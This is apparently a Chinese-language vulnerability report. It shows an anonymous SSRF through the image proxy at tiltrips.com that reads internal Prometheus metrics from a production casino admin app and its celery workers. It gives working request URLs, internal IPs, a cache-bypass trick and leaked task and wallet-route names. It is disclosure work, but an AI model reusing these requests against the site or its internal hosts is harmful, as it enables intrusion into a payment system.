# 生产 admin-casino / celery worker Prometheus 指标匿名可读（经图片代理 GET-SSRF）

## 入口
https://tiltrips.com/cdn/images/{randhex}/?url=<urlencoded internal http url>
- {randhex} 只是缓存键；后端缓存 key = md5(url)，换 hash 可绕过缓存。
- 代理只透传上游 2xx body，非 2xx 时拿不到内容。
- 匿名可用，无需 Cookie / Authorization。

## 工件 1：admin-casino Django web (:8000, prod)
GET https://tiltrips.com/cdn/images/i19985a1/?url=http%3A%2F%2F10.3.44.48%3A8000%2Fmetrics
Host: tiltrips.com
User-Agent: Mozilla/5.0

HTTP/2 200
content-type: text/plain; version=1.0.0; charset=utf-8
221247 bytes

# HELP python_gc_objects_collected_total ...
monkeytilt_app_info{debug="False",environment="prod",version="0.13.223"} 1.0
django_http_requests_total_by_view_transport_method_total{method="GET",view="support:api_tickets"} ...
django_http_responses_total_by_status_view_method_total{method="GET",status="200",view="support:api_tickets"} 50.0

泄露面：64 个 Django view 名（含 support:api_tickets、event-track、rum-intake）、模板清单、
运行环境标识（prod / debug=False / v0.13.223）。

## 工件 2：celery worker A (:9090)
GET https://tiltrips.com/cdn/images/i19985a2/?url=http%3A%2F%2F10.3.44.50%3A9090%2Fmetrics
Host: tiltrips.com

HTTP/2 200
content-type: text/plain; version=0.0.4; charset=utf-8
112364 bytes

celery_tasks_total{name="apps.notifications.tasks.send_withdrawal_notification_task",status="SUCCESS"} 1.0
celery_tasks_total{name="realtime.tasks.reconcile_wallet_cache_authoritative",status="SUCCESS"} 365.0
wallet_read_route_total{route="ledger_fallback_legacy"} 179.0
wallet_read_route_total{route="elantil"} 176.0

## 工件 3：celery worker B (:9090) —— 证明非单点失误
GET https://tiltrips.com/cdn/images/i19985a3/?url=http%3A%2F%2F10.3.76.1%3A9090%2Fmetrics
Host: tiltrips.com

HTTP/2 200
content-type: text/plain; version=0.0.4; charset=utf-8
31559 bytes

ws_connections_active{pid="14"} 0.0
celery_tasks_total{name="player.award_season_points"} 82.0

## 判据
1. 200 + text/plain; version=1.0.0（Django）或 0.0.4（prometheus_client）。
2. web 侧出现 <brand>_app_info{debug="False",environment="prod",...}。
3. worker 侧出现 celery_tasks_total{name="<pkg>.<mod>.tasks.<fn>",status=...}。
三条齐 = 生产指标匿名可读，且明确是 prod 不是 dev。

## 结论用途
- celery task name = Python 模块路径，可直接推导出款/通知/对账代码位置。
- view 标签 = URL namespace + view 名，用于拼路由。
- wallet_read_route 三条 route 揭示钱包读通道（主 ledger / elantil 通道 / 降级旧链路）及调用比。
- 指标本身不含金额与 PII，定级 info-leak/medium 即可；不要把它吹成资金泄露。
